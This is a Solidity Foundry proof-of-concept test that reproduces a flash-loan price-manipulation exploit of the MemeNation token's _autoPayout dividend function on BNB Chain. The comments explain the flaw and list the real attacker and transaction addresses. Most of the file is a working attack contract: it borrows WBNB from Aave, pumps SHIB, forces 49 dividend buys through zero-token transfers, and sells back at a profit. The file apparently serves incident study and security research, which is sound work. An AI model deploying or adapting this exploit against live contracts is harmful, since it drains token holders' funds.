// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 0.5907 BNB of holders' dividends spent by MemeNation at the attacker's price in this tx; the attacker made 0.3455 WBNB. The same attack ran in two more txs on 2026-12-17 (MemeNation spent 1.6359 and 0.6925 BNB)
// Attacker : https://bscscan.com/address/0x6d122ea768ee5d036cb176fd47624baac218a5b7
// Attack Contract : https://bscscan.com/address/0x96cda8cd6f2955a9cf1a615b2dd2fc07c1160cc5
// Vulnerable Contract : https://bscscan.com/address/0xef9a61e7a7c4d2249c740c4c0458c992598c4714
// Attack Tx : https://bscscan.com/tx/0x79e16a5a2744258b0af95794297a5c27fc6cfe81665add58ba5e8fdeefd6b70b
//   the two other txs: https://bscscan.com/tx/0x13be45b55d39d721fc4256d67015ba75bec7e75fa412fac7d9e1f74e00706381,
//                      https://bscscan.com/tx/0x48ad935e61ec7fbb1745591c7719b40d0fae3ca1315d82f83352c01fada71811

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xef9a61e7a7c4d2249c740c4c0458c992598c4714#code (MemeNation, MEMEN; _autoPayout)
// Victim : MemeNation holders, whose BNB dividends are swapped to the reward token at the attacker's price
// Reward token SHIBA INU : https://bscscan.com/address/0x2859e4544c4bb03966803b044a93563bd2d0dd4d
// Flash loan : Aave V3 on BSC, 82.8 WBNB, premium 0.0414 WBNB

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136154297394143654
//
// Every MemeNation transfer that is not from or to an excluded address ends in _autoPayout(): it adds up the unpaid
// BNB dividends of the next AutoPayoutCount (5) holders in the payout list, swaps that BNB for the current reward
// token through PancakeSwap (swapExactETHForTokensSupportingFeeOnTransferTokens, amountOutMin 0) and sends the tokens
// to those holders. A transfer of 0 tokens is enough, so anyone can make the contract buy the reward token as many
// times as they like, at whatever price the pool has at that moment.
//
// The attacker flash-borrows 82.8 WBNB from Aave V3 (flashLoanSimple), buys SHIB with it, sends 0 MEMEN 49 times
// (each one makes MemeNation buy SHIB with up to five holders' dividends), sells the SHIB back into the pool those
// buys pushed up, and repays.
//
// The PoC runs the same sequence from a fresh contract on the block before the attack: MemeNation spends
// 0.590718323011710338 BNB and the profit is 0.345491803392314564 WBNB, both equal to the attack tx to the wei.
//
// Run with --evm-version cancun: the Aave V3 pool reverts under shanghai.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface IAavePool {
    function flashLoanSimple(
        address receiver,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract MemeNation_exp is BaseTestWithBalanceLog {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    address constant MEMEN = 0xeF9a61e7A7c4D2249c740c4c0458c992598c4714;

    MemeNationAttacker attackContract;

    function setUp() public {
        vm.createSelectFork("bsc", 139_936_776 - 1);
        attackContract = new MemeNationAttacker();
        attacker = address(attackContract);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(MEMEN, "MemeNation");
        vm.label(0x2859e4544C4bB03966803b044A93563Bd2D0DD4D, "SHIB");
        vm.label(0x10ED43C718714eb63d5aA57B78B54704E256024E, "PancakeSwap V2 Router");
        vm.label(0x6807dc923806fE8Fd134338EABCA509979a7e0cB, "Aave V3 Pool");
    }

    function testExploit() public balanceLog {
        uint256 memenBnb = MEMEN.balance;

        attackContract.attack();

        uint256 spent = memenBnb - MEMEN.balance;
        uint256 profit = WBNB.balanceOf(address(attackContract));
        emit log_named_decimal_uint("MemeNation BNB spent on SHIB", spent, 18);
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        // Both from the attack tx: the BNB MemeNation sent to the router, and the WBNB the attack contract sent out.
        assertEq(spent, 590_718_323_011_710_338);
        assertEq(profit, 345_491_803_392_314_564);
    }
}

contract MemeNationAttacker {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SHIB = IERC20(0x2859e4544C4bB03966803b044A93563Bd2D0DD4D);
    IERC20 constant MEMEN = IERC20(0xeF9a61e7A7c4D2249c740c4c0458c992598c4714);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IAavePool constant AAVE = IAavePool(0x6807dc923806fE8Fd134338EABCA509979a7e0cB);
    address constant RECIPIENT = 0xeDdCc31d69efaaeb1d0F7763019b1AAE38Eb441C; // the attack's 0-token transfer target

    uint256 constant LOAN = 0x47cc85152d8692167; // 82.80 WBNB, the attack's loan
    uint256 constant PAYOUT_CALLS = 49; // as in the attack

    function attack() external {
        AAVE.flashLoanSimple(address(this), address(WBNB), LOAN, "", 0);
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "not Aave");
        WBNB.approve(address(ROUTER), type(uint256).max);
        SHIB.approve(address(ROUTER), type(uint256).max);

        // 1. Buy SHIB with the whole loan: the SHIB/WBNB price goes up.
        swap(address(WBNB), address(SHIB), amount);

        // 2. Each 0-token transfer makes MemeNation buy SHIB with the next five holders' BNB dividends.
        for (uint256 i = 0; i < PAYOUT_CALLS; i++) {
            MEMEN.transfer(RECIPIENT, 0);
        }

        // 3. Sell the SHIB back into the pool the forced buys paid into; Aave pulls the loan and its premium back.
        swap(address(SHIB), address(WBNB), SHIB.balanceOf(address(this)));
        WBNB.approve(address(AAVE), amount + premium);
        return true;
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
